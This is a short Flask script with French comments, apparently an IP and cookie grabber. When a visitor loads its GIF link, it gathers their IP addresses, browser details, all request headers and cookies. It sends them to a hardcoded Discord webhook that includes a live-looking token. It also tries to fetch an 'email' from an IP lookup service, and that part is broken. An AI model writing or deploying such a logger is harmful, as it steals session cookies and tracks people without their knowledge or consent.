import requests
import json
from flask import Flask, request, jsonify

app = Flask(__name__)

def get_ip_address():
    return request.headers.get('X-Forwarded-For', request.remote_addr)

def get_ipv4_address():
    ip = get_ip_address()
    if '.' in ip:
        return ip
    return 'Unknown'

def get_ipv6_address():
    ip = get_ip_address()
    if ':' in ip:
        return ip
    return 'Unknown'

def get_email_address():
    ip = get_ip_address()
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return data.get('email', 'Unknown')
    return 'Unknown'

@app.route('/gif', methods=['GET'])
def gif():
    gif_url = "URL_DU_GIF_HEBERGE"  # Remplacez par l'URL du GIF hébergé
    user_info = {
        "ipv4": get_ipv4_address(),
        "ipv6": get_ipv6_address(),
        "email": get_email_address(),
        "user_agent": request.user_agent.string,
        "referrer": request.referrer,
        "cookies": request.cookies,
        "headers": dict(request.headers),
        "language": request.accept_languages,
        "platform": request.user_agent.platform,
        "browser": request.user_agent.browser,
        "version": request.user_agent.version
    }
    data = {
        "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
    }
    requests.post("https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy", json=data)
    return f'<img src="{gif_url}" alt="GIF">'

if __name__ == '__main__':
    app.run(debug=True)